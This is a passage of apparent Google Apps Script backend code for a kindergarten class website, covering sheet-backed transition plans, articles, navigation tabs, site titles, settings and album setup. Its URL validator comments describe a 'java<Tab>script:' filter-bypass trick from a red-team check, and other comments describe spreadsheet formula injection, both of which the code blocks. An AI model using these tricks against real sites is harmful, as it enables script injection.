        const cell = semSheet.getRange(i + 1, colIdx + 1);
        cell.setNumberFormat('@');
        cell.setValue(fileId);
        clearAppDataCache_();
        return { success: true, message: fileId ? '總覽圖已設定！' : '已清除總覽圖。', fileId: fileId };
      }
    }
    return { success: false, error: '找不到學期「' + sem + '」（學期清單在試算表 ThemeSemesters 工作表）。' };
  } catch (err) {
    return { success: false, error: '儲存總覽圖失敗: ' + err.toString() };
  }
}

// -------------------------------------------------------------
// 幼小銜接：TransitionPlan（銜接計畫項目）與 TransitionArticles（銜接文章重點）。一年整理一次，前台「幼小銜接」頁。
// TransitionPlan：id、year（學年度，例如「115 學年度」）、category（能力類別）、order（同學年同類別內的順序）、
//   kind（在園＝幼兒園做的／在家＝家庭參與／一起＝園所與家庭共同培養的能力）、text、updatedAt。
// TransitionArticles：id、order、title、source（出處）、url（原文連結，選填，只接受 http/https）、
//   summary（摘要）、points（重點，一行一點）、bubbles（孩子的心聲，一行一句）、quote（金句）、updatedAt。
// 文章請放「自己寫的摘要＋短引言＋原文連結」，不要貼整篇他人文章（著作權）。
// -------------------------------------------------------------
const TR_PLAN_SHEET = 'TransitionPlan';
const TR_PLAN_HEADERS = ['id', 'year', 'category', 'order', 'kind', 'text', 'updatedAt'];
const TR_KINDS = ['在園', '在家', '一起'];
const TR_ART_SHEET = 'TransitionArticles';
const TR_ART_HEADERS = ['id', 'order', 'title', 'source', 'url', 'summary', 'points', 'bubbles', 'quote', 'updatedAt'];
const TR_YEAR_MAX = 30, TR_CATEGORY_MAX = 30, TR_TEXT_MAX = 200, TR_ORDER_MAX = 999, TR_MAX_ROWS = 400;
const TR_ART_LIMITS = { title: 100, source: 100, url: 500, summary: 3000, points: 1500, bubbles: 1000, quote: 200 };
const TR_ART_MAX_ROWS = 30;

/** 確保工作表存在、欄位齊全（缺少的補在右邊）。 */
function ensureTrSheet_(name, headers) {
  const ss = getSpreadsheet_();
  if (!ss) throw new Error('無法開啟 Google 試算表');
  let sheet = ss.getSheetByName(name);
  if (!sheet) {
    sheet = ss.insertSheet(name);
    sheet.appendRow(headers);
    sheet.getRange(1, 1, 1, headers.length).setFontWeight('bold').setBackground('#FEF3C7');
    sheet.setFrozenRows(1);
  } else {
    const lastCol = Math.max(sheet.getLastColumn(), 1);
    const have = sheet.getRange(1, 1, 1, lastCol).getValues()[0].map(function(h) { return String(h).trim(); });
    headers.forEach(function(h) {
      if (have.indexOf(h) === -1) {
        sheet.getRange(1, have.length + 1).setValue(h).setFontWeight('bold').setBackground('#FEF3C7');
        have.push(h);
      }
    });
  }
  return sheet;
}

function trStr_(v) { return String(v === undefined || v === null ? '' : v).trim(); }
function trOrderOf_(v) { const n = Math.floor(Number(v)); return (isFinite(n) && n >= 1 && n <= TR_ORDER_MAX) ? n : TR_ORDER_MAX + 1; }
/** 原文連結：只接受 http/https，其他一律當成沒有。 */
/**
 * 儲存到試算表、之後會被前台放進 href／src 的網址欄位的驗證（2026-10-23 紅隊檢查 M-1）。
 * 空白可以（回傳 value ''）；否則必須是 http:// 或 https:// 開頭，不能含空白、Tab、換行或其他控制字元——
 * 瀏覽器解析網址時會吞掉 Tab 與換行，「java<Tab>script:」會變回 javascript:，拿來繞過前台過濾。
 * opts.allowRelative：允許沒有協定的相對路徑（網站自己的圖片，例如 spotlight-fluoride.jpg）；opts.allowDataImage：允許 data:image/…。
 * 回傳 { value } 或 { error }。
 */
function checkStoredUrl_(u, opts) {
  opts = opts || {};
  if (u === undefined || u === null) return { value: '' };
  if (typeof u !== 'string') return { error: '網址必須是文字' };
  const v = u.trim();
  if (!v) return { value: '' };
  if (v.length > 2000) return { error: '網址太長（最多 2000 字）' };
  for (let i = 0; i < v.length; i++) {
    const c = v.charCodeAt(i);
    if (c <= 32 || c === 127) return { error: '網址不能含有空白或控制字元（Tab、換行）' };
  }
  if (/^https?:\/\/./i.test(v)) return { value: v };
  if (opts.allowDataImage && /^data:image\/[a-z0-9.+-]+[;,]/i.test(v)) return { value: v };
  if (opts.allowRelative && !/^[a-z][a-z0-9+.-]*:/i.test(v) && v.indexOf('//') !== 0 && v.indexOf('\\') === -1) return { value: v };
  return { error: '網址必須是 http:// 或 https:// 開頭' };
}

function trSafeUrl_(v) { const u = trStr_(v); return /^https?:\/\/[^\s"'<>]+$/i.test(u) ? u : ''; }

/** 計畫項目：略過沒有學年度、類別、內容或種類不合法的列；依學年度、原列順序（類別第一次出現的順序）、類別內順序排列。 */
function parseTransitionPlan_(rows) {
  const list = [], catFirst = {};
  (rows || []).forEach(function(r, i) {
    if (!r) return;
    const year = trStr_(r.year), category = trStr_(r.category), kind = trStr_(r.kind), text = trStr_(r.text);
    if (!year || !category || !text || TR_KINDS.indexOf(kind) === -1) return;
    const ck = year + '\u0001' + category;
    if (catFirst[ck] === undefined) catFirst[ck] = i;
    list.push({ id: trStr_(r.id), year: year, category: category.slice(0, TR_CATEGORY_MAX), order: trOrderOf_(r.order), kind: kind, text: text.slice(0, TR_TEXT_MAX), updatedAt: trStr_(r.updatedAt), _c: catFirst[ck], _i: i });
  });
  list.sort(function(a, b) { return (a.year < b.year ? -1 : a.year > b.year ? 1 : 0) || (a._c - b._c) || (a.order - b.order) || (a._i - b._i); });
  list.forEach(function(t) { delete t._c; delete t._i; });
  return list;
}

/** 文章：略過沒有標題的列；依順序、原列順序。 */
function parseTransitionArticles_(rows) {
  const list = [];
  (rows || []).forEach(function(r, i) {
    if (!r) return;
    const title = trStr_(r.title);
    if (!title) return;
    const a = { id: trStr_(r.id), order: trOrderOf_(r.order), _i: i };
    Object.keys(TR_ART_LIMITS).forEach(function(k) { a[k] = (k === 'url' ? trSafeUrl_(r[k]) : trStr_(r[k])).slice(0, TR_ART_LIMITS[k]); });
    a.title = title.slice(0, TR_ART_LIMITS.title);
    a.updatedAt = trStr_(r.updatedAt);
    list.push(a);
  });
  list.sort(function(a, b) { return (a.order - b.order) || (a._i - b._i); });
  list.forEach(function(a) { delete a._i; });
  return list;
}

function getTransitionData_() {
  return {
    plan: parseTransitionPlan_(getSheetDataAsObjects_(ensureTrSheet_(TR_PLAN_SHEET, TR_PLAN_HEADERS))),
    articles: parseTransitionArticles_(getSheetDataAsObjects_(ensureTrSheet_(TR_ART_SHEET, TR_ART_HEADERS)))
  };
}

function trNewId_(prefix) {
  return prefix + '-' + Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss') + '-' + Utilities.getUuid().replace(/-/g, '').slice(0, 4);
}

/** 依標題把 fieldMap 寫進指定列；文字欄設成純文字格式（避免「=」開頭被當成公式）。 */
function trWriteRow_(sheet, headers, row, fieldMap, numCols) {
  headers.forEach(function(h, c) {
    if (fieldMap[h] === undefined) return;
    const cell = sheet.getRange(row, c + 1);
    if ((numCols || []).indexOf(h) === -1) cell.setNumberFormat('@');
    cell.setValue(fieldMap[h]);
  });
}

function trFindRow_(data, idIdx, id) {
  if (!id) return -1;
  for (let i = 1; i < data.length; i++) if (String(data[i][idIdx]) === id) return i + 1;
  return -1;
}

function validateTransitionItem_(d) {
  d = d || {};
  const year = trStr_(d.year), category = trStr_(d.category), kind = trStr_(d.kind), text = trStr_(d.text);
  if (!year) return { error: '請選擇學年度！' };
  if (year.length > TR_YEAR_MAX) return { error: '學年度名稱太長。' };
  if (!category) return { error: '請輸入能力類別！' };
  if (category.length > TR_CATEGORY_MAX) return { error: '能力類別最多 ' + TR_CATEGORY_MAX + ' 字。' };
  if (TR_KINDS.indexOf(kind) === -1) return { error: '請選擇誰來做（' + TR_KINDS.join('／') + '）！' };
  if (!text) return { error: '請輸入項目內容！' };
  if (text.length > TR_TEXT_MAX) return { error: '項目內容最多 ' + TR_TEXT_MAX + ' 字。' };
  let order = null;
  if (d.order !== undefined && d.order !== null && String(d.order).trim() !== '') {
    order = Math.floor(Number(d.order));
    if (!isFinite(order) || order < 1 || order > TR_ORDER_MAX) return { error: '順序請填 1～' + TR_ORDER_MAX + ' 的整數。' };
  }
  return { value: { year: year, category: category, kind: kind, text: text, order: order } };
}

/** 新增 / 更新一個銜接計畫項目（以 id 為鍵）。順序留白：編輯時（學年度與類別沒變）維持原順序，其餘接在同學年同類別最後。 */
function saveTransitionItem(itemData, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const v = validateTransitionItem_(itemData);
    if (v.error) return { success: false, error: v.error };
    const t = v.value;
    const sheet = ensureTrSheet_(TR_PLAN_SHEET, TR_PLAN_HEADERS);
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const ix = function(h) { return headers.indexOf(h); };
    let targetRow = trFindRow_(data, ix('id'), trStr_(itemData && itemData.id));
    if (targetRow === -1 && data.length - 1 >= TR_MAX_ROWS) return { success: false, error: '銜接計畫項目已達上限（' + TR_MAX_ROWS + ' 筆），請先刪除不用的舊資料。' };
    let order = t.order;
    if (order === null && targetRow !== -1 && trStr_(data[targetRow - 1][ix('year')]) === t.year && trStr_(data[targetRow - 1][ix('category')]) === t.category) {
      const keep = trOrderOf_(data[targetRow - 1][ix('order')]);
      if (keep <= TR_ORDER_MAX) order = keep;
    }
    if (order === null) {
      let max = 0;
      for (let i = 1; i < data.length; i++) {
        if (i + 1 !== targetRow && trStr_(data[i][ix('year')]) === t.year && trStr_(data[i][ix('category')]) === t.category) {
          const o = trOrderOf_(data[i][ix('order')]);
          if (o <= TR_ORDER_MAX && o > max) max = o;
        }
      }
      order = Math.min(max + 1, TR_ORDER_MAX);
    }
    const id = targetRow === -1 ? trNewId_('TRP') : trStr_(itemData.id);
    if (targetRow === -1) targetRow = sheet.getLastRow() + 1;
    trWriteRow_(sheet, headers, targetRow, { id: id, year: t.year, category: t.category, order: order, kind: t.kind, text: t.text, updatedAt: Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd') }, ['order']);
    clearAppDataCache_();
    return { success: true, message: '銜接計畫項目已儲存！', itemId: id, order: order };
  } catch (err) {
    return { success: false, error: '儲存銜接計畫項目失敗: ' + err.toString() };
  }
}

function trDeleteById_(sheetName, headers, id, notFound) {
  const key = trStr_(id);
  if (!key) return { success: false, error: '缺少編號' };
  const sheet = ensureTrSheet_(sheetName, headers);
  const data = sheet.getDataRange().getValues();
  const row = trFindRow_(data, data[0].map(function(h) { return String(h).trim(); }).indexOf('id'), key);
  if (row === -1) return { success: false, error: notFound };
  sheet.deleteRow(row);
  clearAppDataCache_();
  return { success: true, message: '已刪除！' };
}

function deleteTransitionItem(itemId, password) {
  if (!checkPassword(password)) return authFail_();
  try { return trDeleteById_(TR_PLAN_SHEET, TR_PLAN_HEADERS, itemId, '找不到該項目編號'); }
  catch (err) { return { success: false, error: err.toString() }; }
}

/** 把某學年度的計畫項目整批複製到另一個學年度（目標學年度必須還沒有任何項目；超過上限整批拒絕）。 */
function copyTransitionYear(fromYear, toYear, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const from = trStr_(fromYear), to = trStr_(toYear);
    if (!from || !to) return { success: false, error: '請選擇要複製的學年度與目標學年度！' };
    if (to.length > TR_YEAR_MAX) return { success: false, error: '學年度名稱太長。' };
    if (from === to) return { success: false, error: '來源與目標學年度不能相同！' };
    const sheet = ensureTrSheet_(TR_PLAN_SHEET, TR_PLAN_HEADERS);
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const yIdx = headers.indexOf('year');
    const sources = parseTransitionPlan_(getSheetDataAsObjects_(sheet).filter(function(r) { return trStr_(r.year) === from; }));
    if (sources.length === 0) return { success: false, error: '「' + from + '」沒有任何計畫項目可以複製。' };
    for (let i = 1; i < data.length; i++) if (trStr_(data[i][yIdx]) === to) return { success: false, error: '「' + to + '」已經有計畫項目，為避免重複不會覆蓋；請先刪除，或逐筆新增。' };
    if (data.length - 1 + sources.length > TR_MAX_ROWS) return { success: false, error: '銜接計畫項目已達上限（' + TR_MAX_ROWS + ' 筆），請先刪除不用的舊資料。' };
    const today = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd');
    const stamp = Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyyMMddHHmmss');
    let row = sheet.getLastRow() + 1;
    sources.forEach(function(t, i) {
      trWriteRow_(sheet, headers, row++, { id: 'TRP-' + stamp + '-' + ('00' + (i + 1)).slice(-3) + Utilities.getUuid().replace(/-/g, '').slice(0, 3), year: to, category: t.category, order: t.order, kind: t.kind, text: t.text, updatedAt: today }, ['order']);
    });
    clearAppDataCache_();
    return { success: true, message: '已把「' + from + '」的 ' + sources.length + ' 個項目複製到「' + to + '」！', count: sources.length };
  } catch (err) {
    return { success: false, error: '複製銜接計畫失敗: ' + err.toString() };
  }
}

function validateTransitionArticle_(d) {
  d = d || {};
  const v = {};
  for (const k in TR_ART_LIMITS) {
    v[k] = String(d[k] === undefined || d[k] === null ? '' : d[k]).replace(/\r\n?/g, '\n').trim();
    if (v[k].length > TR_ART_LIMITS[k]) return { error: '「' + ({ title: '標題', source: '出處', url: '原文連結', summary: '摘要', points: '重點', bubbles: '孩子的心聲', quote: '金句' })[k] + '」最多 ' + TR_ART_LIMITS[k] + ' 字。' };
  }
  if (!v.title) return { error: '請輸入文章標題！' };
  if (v.url && !trSafeUrl_(v.url)) return { error: '原文連結請貼 http:// 或 https:// 開頭的網址。' };
  let order = null;
  if (d.order !== undefined && d.order !== null && String(d.order).trim() !== '') {
    order = Math.floor(Number(d.order));
    if (!isFinite(order) || order < 1 || order > TR_ORDER_MAX) return { error: '順序請填 1～' + TR_ORDER_MAX + ' 的整數。' };
  }
  v.order = order;
  return { value: v };
}

/** 新增 / 更新一篇銜接文章（以 id 為鍵）。順序留白：編輯時維持原順序，新增時排最後。 */
function saveTransitionArticle(articleData, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    const r = validateTransitionArticle_(articleData);
    if (r.error) return { success: false, error: r.error };
    const a = r.value;
    const sheet = ensureTrSheet_(TR_ART_SHEET, TR_ART_HEADERS);
    const data = sheet.getDataRange().getValues();
    const headers = data[0].map(function(h) { return String(h).trim(); });
    const oIdx = headers.indexOf('order');
    let targetRow = trFindRow_(data, headers.indexOf('id'), trStr_(articleData && articleData.id));
    if (targetRow === -1 && data.length - 1 >= TR_ART_MAX_ROWS) return { success: false, error: '銜接文章已達上限（' + TR_ART_MAX_ROWS + ' 篇）。' };
    let order = a.order;
    if (order === null && targetRow !== -1) { const keep = trOrderOf_(data[targetRow - 1][oIdx]); if (keep <= TR_ORDER_MAX) order = keep; }
    if (order === null) {
      let max = 0;
      for (let i = 1; i < data.length; i++) { const o = trOrderOf_(data[i][oIdx]); if (i + 1 !== targetRow && o <= TR_ORDER_MAX && o > max) max = o; }
      order = Math.min(max + 1, TR_ORDER_MAX);
    }
    const id = targetRow === -1 ? trNewId_('TRA') : trStr_(articleData.id);
    if (targetRow === -1) targetRow = sheet.getLastRow() + 1;
    trWriteRow_(sheet, headers, targetRow, { id: id, order: order, title: a.title, source: a.source, url: a.url, summary: a.summary, points: a.points, bubbles: a.bubbles, quote: a.quote, updatedAt: Utilities.formatDate(new Date(), 'Asia/Taipei', 'yyyy-MM-dd') }, ['order']);
    clearAppDataCache_();
    return { success: true, message: '銜接文章已儲存！', articleId: id, order: order };
  } catch (err) {
    return { success: false, error: '儲存銜接文章失敗: ' + err.toString() };
  }
}

function deleteTransitionArticle(articleId, password) {
  if (!checkPassword(password)) return authFail_();
  try { return trDeleteById_(TR_ART_SHEET, TR_ART_HEADERS, articleId, '找不到該文章編號'); }
  catch (err) { return { success: false, error: err.toString() }; }
}

// -------------------------------------------------------------
// 手機底部導覽列：Settings 工作表的 MOBILE_NAV_TABS（逗號分隔的頁籤代號，正好 4 個；空白＝用前端預設）。
// -------------------------------------------------------------
const MOBILE_NAV_KEY = 'MOBILE_NAV_TABS';
const MOBILE_NAV_ALLOWED = ['home', 'themes', 'tasks', 'transition', 'albums', 'songs', 'docs'];
const MOBILE_NAV_COUNT = 4;

/** 儲存格文字 → 頁籤代號陣列：只留允許的代號、去重複、最多 4 個；看不懂就回空陣列（前端用預設）。 */
function parseMobileNavTabs_(v) {
  const out = [];
  String(v === undefined || v === null ? '' : v).split(/[,，\s]+/).forEach(function(k) {
    const key = k.trim();
    if (key && MOBILE_NAV_ALLOWED.indexOf(key) !== -1 && out.indexOf(key) === -1 && out.length < MOBILE_NAV_COUNT) out.push(key);
  });
  return out;
}

/** 設定手機底部導覽列的 4 個頁籤（順序即左到右）。Settings 沒有這一列時自動新增。 */
function saveMobileNav(tabs, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    if (!Array.isArray(tabs)) return { success: false, error: '格式不正確' };
    const list = tabs.map(function(k) { return String(k === undefined || k === null ? '' : k).trim(); });
    if (list.length !== MOBILE_NAV_COUNT) return { success: false, error: '請選滿 ' + MOBILE_NAV_COUNT + ' 個項目。' };
    for (let i = 0; i < list.length; i++) {
      if (MOBILE_NAV_ALLOWED.indexOf(list[i]) === -1) return { success: false, error: '有不認得的頁面：' + list[i] };
      if (list.indexOf(list[i]) !== i) return { success: false, error: '同一個頁面不能放兩次。' };
    }
    const value = list.join(',');
    const sheet = getSpreadsheet_().getSheetByName('Settings');
    if (!sheet) return { success: false, error: '找不到 Settings 工作表' };
    const data = sheet.getDataRange().getValues();
    let row = -1;
    for (let i = 1; i < data.length; i++) { if (String(data[i][0]).trim() === MOBILE_NAV_KEY) { row = i + 1; break; } }
    if (row === -1) { row = sheet.getLastRow() + 1; sheet.getRange(row, 1).setValue(MOBILE_NAV_KEY); }
    const cell = sheet.getRange(row, 2);
    cell.setNumberFormat('@');
    cell.setValue(value);
    clearAppDataCache_();
    return { success: true, message: '手機底部導覽列已更新！', tabs: list };
  } catch (err) {
    return { success: false, error: '儲存手機導覽列失敗: ' + err.toString() };
  }
}

// -------------------------------------------------------------
// 介面標題（2026-10-19）：頁首的基金會名稱、學校名稱、班級名稱、標籤，頁尾的聯絡資訊、標語。
// 存在 Settings 工作表（key／value）；空白＝使用程式內建的預設文字（所以不會因為不小心清空而讓頁首變空白）。
// 英文介面：名稱類（基金會、學校、班級、標籤）走「英文對照→名稱」，內容類（聯絡資訊、標語）走「英文對照→內容」，
// 所以自訂的文字會被蒐集進那兩張對照表（見 collectNameSources_／collectTextSources_）；沒自訂時前台用內建英文。
// -------------------------------------------------------------
const SITE_TITLE_FIELDS_ = [
  { prop: 'headerFoundation', key: 'HEADER_FOUNDATION', area: '頁首', label: '基金會名稱', kind: 'name', max: 30, zh: '三之三生命教育基金會' },
  { prop: 'headerSchool', key: 'HEADER_SCHOOL', area: '頁首', label: '學校名稱', kind: 'name', max: 40, zh: '新北市桃子腳非營利幼兒園' },
  { prop: 'headerClass', key: 'HEADER_CLASS', area: '頁首', label: '班級名稱', kind: 'name', max: 20, zh: '諾貝爾 A 班' },
  { prop: 'headerBadge', key: 'HEADER_BADGE', area: '頁首', label: '標籤', kind: 'name', max: 20, zh: 'Happy Life' },
  { prop: 'footerContact', key: 'FOOTER_CONTACT', area: '頁尾', label: '聯絡資訊', kind: 'text', max: 80, zh: 'TEL：02-2668-8249｜FAX：02-2668-8245' },
  { prop: 'footerMotto', key: 'FOOTER_MOTTO', area: '頁尾', label: '標語', kind: 'text', max: 60, zh: '用愛陪伴孩子成長的每一步' },
  // 網址類（kind: 'url'）：沒有預設文字，空白＝不顯示；只收 https 網址，不進英文對照
  { prop: 'footerLineUrl', key: 'FOOTER_LINE_URL', area: '頁尾', label: 'LINE 連結', kind: 'url', max: 300, zh: '' }
];

/** 控制字元（含換行、Tab）換成空白、收斂空白、去頭尾。 */
function cleanSiteTitle_(v) {
  return String(v === undefined || v === null ? '' : v).replace(/[\u0000-\u001f\u007f]/g, ' ').replace(/[\s　]+/g, ' ').trim();
}

/** 網址類欄位：必須是 https:// 開頭、沒有空白、不超過上限（超過不截短，截短會變成錯誤的連結）。 */
function siteTitleUrlOk_(v, max) {
  return v.length <= max && /^https:\/\/\S+$/i.test(v);
}

/** 儲存格 → 公開用的值：清理、截到上限；和預設文字相同就當作沒自訂（空字串）。 */
function siteTitleValue_(field, raw) {
  let v = cleanSiteTitle_(Object.prototype.toString.call(raw) === '[object Date]' ? '' : raw);
  if (field.kind === 'url') return siteTitleUrlOk_(v, field.max) ? v : '';
  if (v.length > field.max) v = v.slice(0, field.max);
  return normalizeName_(v) === normalizeName_(field.zh) ? '' : v;
}

/** Settings 物件 → 六個公開欄位（只輸出這六個，不會帶出密碼等其他設定）。 */
function siteTitlesFromSettings_(settings) {
  const out = {};
  const st = settings || {};
  SITE_TITLE_FIELDS_.forEach(function(f) { out[f.prop] = siteTitleValue_(f, st[f.key]); });
  return out;
}

/** 目前有自訂（非空白）的欄位：[{ field, value }]，供英文對照蒐集。 */
function siteTitleCustoms_(ss) {
  const sheet = ss ? ss.getSheetByName('Settings') : null;
  const vals = siteTitlesFromSettings_(getSettingsObject_(sheet));
  return SITE_TITLE_FIELDS_.filter(function(f) { return vals[f.prop] !== ''; }).map(function(f) { return { field: f, value: vals[f.prop] }; });
}

/**
 * 儲存介面標題。titles 是 { 欄位名: 文字 }，只處理有傳的欄位；空字串或 null＝清除自訂、恢復預設。
 * 有任何一筆不合法（不認得的欄位、不是字串、超過長度）就整批拒絕，什麼都不寫。
 */
function saveSiteTitles(titles, password) {
  if (!checkPassword(password)) return authFail_();
  try {
    if (!titles || typeof titles !== 'object' || Array.isArray(titles)) return { success: false, error: '格式不正確' };
    const byProp = Object.create(null);
    SITE_TITLE_FIELDS_.forEach(function(f) { byProp[f.prop] = f; });
    const updates = [];
    const keys = Object.keys(titles);
    for (let i = 0; i < keys.length; i++) {
      const f = byProp[keys[i]];
      if (!f) return { success: false, error: '不認得的欄位：' + keys[i] };
      const v = titles[keys[i]];
      if (v !== null && v !== undefined && typeof v !== 'string') return { success: false, error: '「' + f.label + '」必須是文字' };
      const clean = cleanSiteTitle_(v);
      if (clean.length > f.max) return { success: false, error: '「' + f.label + '」最多 ' + f.max + ' 字（目前 ' + clean.length + ' 字）' };
      if (f.kind === 'url' && clean && !siteTitleUrlOk_(clean, f.max)) return { success: false, error: '「' + f.label + '」必須是 https:// 開頭的網址（不能有空白）' };
      updates.push([f, normalizeName_(clean) === normalizeName_(f.zh) ? '' : clean]);
    }
    if (!updates.length) return { success: false, error: '沒有要儲存的內容' };

    const sheet = getSpreadsheet_().getSheetByName('Settings');
    if (!sheet) return { success: false, error: '找不到 Settings 工作表' };
    const data = sheet.getDataRange().getValues();
    updates.forEach(function(u) {
      const f = u[0];
      let row = -1;
      for (let i = 1; i < data.length; i++) { if (String(data[i][0]).trim() === f.key) { row = i + 1; break; } }
      if (row === -1) {
        row = sheet.getLastRow() + 1;
        sheet.getRange(row, 1).setValue(f.key);
        sheet.getRange(row, 3).setValue(f.area + '：' + f.label + (f.kind === 'url' ? '（空白＝不顯示）' : '（空白＝使用預設文字）'));
      }
      const cell = sheet.getRange(row, 2);
      cell.setNumberFormat('@');   // 純文字：開頭是 = + - 的內容不會被當成公式
      cell.setValue(u[1]);
    });
    clearAppDataCache_();
    return { success: true, message: '介面標題已更新！', titles: siteTitlesFromSettings_(getSettingsObject_(sheet)) };
  } catch (err) {
    return { success: false, error: '儲存介面標題失敗: ' + err.toString() };
  }
}

/**
 * 更新系統設定（含管理員密碼、跑馬燈文字）
 */
function updateSettings(newSettings, password) {
  if (!checkPassword(password)) return authFail_();
  newSettings = newSettings || {};
  let passwordChanged = false;
  if (newSettings.ADMIN_PASSWORD !== undefined) {
    const np = String(newSettings.ADMIN_PASSWORD || '').trim();
    if (!np) {
      delete newSettings.ADMIN_PASSWORD;   // 空白不得覆蓋密碼（否則所有人都無法登入）
    } else if (np.length < AUTH_MIN_PASSWORD_LENGTH) {
      return { success: false, error: '新密碼至少需要 ' + AUTH_MIN_PASSWORD_LENGTH + ' 個字元。' };
    } else {
      newSettings.ADMIN_PASSWORD = np;
      passwordChanged = true;
    }
  }
  try {
    const ss = getSpreadsheet_();
    const sheet = ss.getSheetByName('Settings');
    const data = sheet.getDataRange().getValues();

    for (let i = 1; i < data.length; i++) {
      const key = String(data[i][0]).trim();
      if (newSettings[key] !== undefined) {
        const cell = sheet.getRange(i + 1, 2);
        cell.setNumberFormat('@');   // 純文字：開頭是 = + - @ 的內容（包含新密碼）原樣存成文字，不會被當成公式
        cell.setValue(newSettings[key]);
      }
    }

    clearAppDataCache_();
    if (passwordChanged) { bumpAuthEpoch_(); clearTrustedDevices_(); }   // 所有人（含目前這個登入）須以新密碼重新登入
    return { success: true, message: passwordChanged ? '密碼已更新，請以新密碼重新登入。' : '系統設定已更新完成！', passwordChanged: passwordChanged };
  } catch (err) {
    return { success: false, error: err.toString() };
  }
}

// -------------------------------------------------------------
// 資料庫初始化與輔助工具函式
// -------------------------------------------------------------

/**
 * 確保 AlbumCategories 與 Albums 兩大工作表存在，若不存在則自動建立、設定格式並匯入資料
 */
function ensureAlbumSheetsExist_() {
  const ss = getSpreadsheet_();
  if (!ss) return { success: false, error: '無法開啟試算表' };

  let createdSheets = [];
  let changed = false; // 只有真的建立／補資料／遷移時才清快取（doGet 每次請求都會呼叫本函式，無條件清除會讓 5 分鐘快取永遠失效）

  // 1. 確保 AlbumCategories 工作表存在（相簿活動類別，可由使用者於試算表自行編輯）
  let albumCatSheet = ss.getSheetByName('AlbumCategories');
  if (!albumCatSheet) {
    albumCatSheet = ss.insertSheet('AlbumCategories');
    albumCatSheet.appendRow(['categoryName']);
    albumCatSheet.getRange(1, 1, 1, 1).setFontWeight('bold').setBackground('#CCFBF1');
    const defaultAlbumCats = [
      ['班級主題'],
      ['全園活動'],
      ['親職活動'],
      ['節慶活動'],
      ['幸福廚房'],
      ['健康檢查'],
      ['戶外踏訪'],
      ['日常生活']
    ];
    albumCatSheet.getRange(2, 1, defaultAlbumCats.length, 1).setValues(defaultAlbumCats);
    albumCatSheet.autoResizeColumns(1, 1);
    createdSheets.push('AlbumCategories');
    changed = true;
  } else if (albumCatSheet.getLastRow() <= 1) {
    // 若工作表存在但只有標題列，補入預設類別
    const defaultAlbumCats = [
      ['班級主題'],
      ['全園活動'],
      ['親職活動'],
      ['節慶活動'],
      ['幸福廚房'],
      ['健康檢查'],
      ['戶外踏訪'],
      ['日常生活']
    ];
    albumCatSheet.getRange(2, 1, defaultAlbumCats.length, 1).setValues(defaultAlbumCats);
    albumCatSheet.autoResizeColumns(1, 1);
    changed = true;
  }

  // 2. 確保 Albums 工作表存在（相簿資料庫紀錄）
  const targetHeaders = ['id', 'category', 'title', 'folderName', 'photoCount', 'coverUrl', 'folderUrl', 'updatedAt', 'coverCandidates', 'videoCount'];
  let albumsSheet = ss.getSheetByName('Albums');
  if (albumsSheet) {
    const data = albumsSheet.getDataRange().getValues();
    if (data.length > 0) {
      const curHeaders = data[0].map(h => String(h).trim());
      // 檢查是否含有 year 或 month 欄位，若有則進行結構遷移移除 year / month
      if (curHeaders.indexOf('year') > -1 || curHeaders.indexOf('month') > -1) {
        const migratedRows = [];
        for (let r = 1; r < data.length; r++) {
          const rowObj = {};
          curHeaders.forEach((h, c) => {
            rowObj[h] = data[r][c];
          });
          const newRow = targetHeaders.map(h => rowObj[h] !== undefined ? rowObj[h] : '');
          migratedRows.push(newRow);
        }
        albumsSheet.clear();
        albumsSheet.appendRow(targetHeaders);
        albumsSheet.getRange(1, 1, 1, targetHeaders.length).setFontWeight('bold').setBackground('#CCFBF1');
        if (migratedRows.length > 0) {
          albumsSheet.getRange(2, 1, migratedRows.length, targetHeaders.length).setValues(migratedRows);
        }
        albumsSheet.autoResizeColumns(1, targetHeaders.length);
        createdSheets.push('Albums(已熱遷移移除活動年月欄位)');
        changed = true;
      }
    }
  } else {
    albumsSheet = ss.insertSheet('Albums');
    albumsSheet.appendRow(targetHeaders);
    albumsSheet.getRange(1, 1, 1, targetHeaders.length).setFontWeight('bold').setBackground('#CCFBF1');

    // 自動掃描 Google Drive ALBUMS_FOLDER_ID 資料夾，直接將現有相簿資料夾載入 Albums 工作表
    let initialAlbums = [];
    try {
      const albumsFolder = DriveApp.getFolderById(ALBUMS_FOLDER_ID);
      const subfolders = albumsFolder.getFolders();
      while (subfolders.hasNext()) {
        const folder = subfolders.next();
        const fName = folder.getName();
        let cat = '班級主題';
        let title = fName;

        const parts = fName.split('_');
        if (parts.length >= 2) {
          title = parts.slice(1).join('_');
        }

        if (title.includes('塗氟') || title.includes('牙') || title.includes('檢查') || title.includes('衛教')) cat = '健康檢查';
        else if (title.includes('幸福廚房') || title.includes('烘焙') || title.includes('點心') || title.includes('手作')) cat = '幸福廚房';
        else if (title.includes('親師') || title.includes('親職') || title.includes('座談') || title.includes('家長')) cat = '親職活動';
        else if (title.includes('節慶') || title.includes('中秋') || title.includes('國慶') || title.includes('新年') || title.includes('萬聖') || title.includes('聖誕')) cat = '節慶活動';
        else if (title.includes('全園') || title.includes('開學') || title.includes('運動會') || title.includes('慶生')) cat = '全園活動';

        let count = 0;
        let cover = '';
        const files = folder.getFiles();
        while (files.hasNext()) {
          const file = files.next();
          const mime = file.getMimeType();
          if (mime.indexOf('image/') === 0) {
            count++;
            if (!cover) {
              cover = 'https://drive.google.com/thumbnail?id=' + file.getId() + '&sz=w600';
            }
          }
        }
        if (!cover) {
          cover = 'https://images.unsplash.com/photo-1503454537195-1dcabb73ffb9?auto=format&fit=crop&w=600&q=80';
        }

        initialAlbums.push([
          folder.getId(),
          cat,
          title,
          fName,
          count,
          cover,
          folder.getUrl(),
          Utilities.formatDate(folder.getLastUpdated(), 'Asia/Taipei', 'yyyy-MM-dd')
        ]);
      }
    } catch (err) {
      console.warn('Scan drive folders for Albums sheet failed: ' + err);
    }

    if (initialAlbums.length > 0) {
